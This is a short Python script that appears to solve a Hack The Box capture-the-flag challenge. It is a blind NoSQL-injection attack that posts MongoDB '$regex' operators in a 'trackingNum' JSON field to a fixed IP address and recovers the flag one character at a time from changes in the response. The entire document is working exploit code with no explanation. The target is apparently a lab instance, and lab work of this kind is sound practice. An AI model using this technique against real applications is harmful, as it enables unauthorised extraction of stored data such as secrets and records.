import requests, string

headers = {
    'Host': '154.57.164.81:40620',
    # 'Content-Length': '40',
    'Accept-Language': 'en-US,en;q=0.9',
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
    'Content-type': 'application/json',
    'Accept': '*/*',
    'Origin': 'http://154.57.164.81:40620',
    'Referer': 'http://154.57.164.81:40620/',
    # 'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive',
}

ans = 'HTB{'
while True:
    ok = False
    for it in "0123456789abcdef}":
        json_data = {
            'trackingNum': {
                '$regex': f'^{ans + it}.*'
            }
        }

        response = requests.post('http://154.57.164.81:40620/index.php', headers = headers, json = json_data, verify = False)
        if 'bmdyy' in response.text:
            ans += it
            print(ans)
            ok = True
            break

    if not ok:
        break
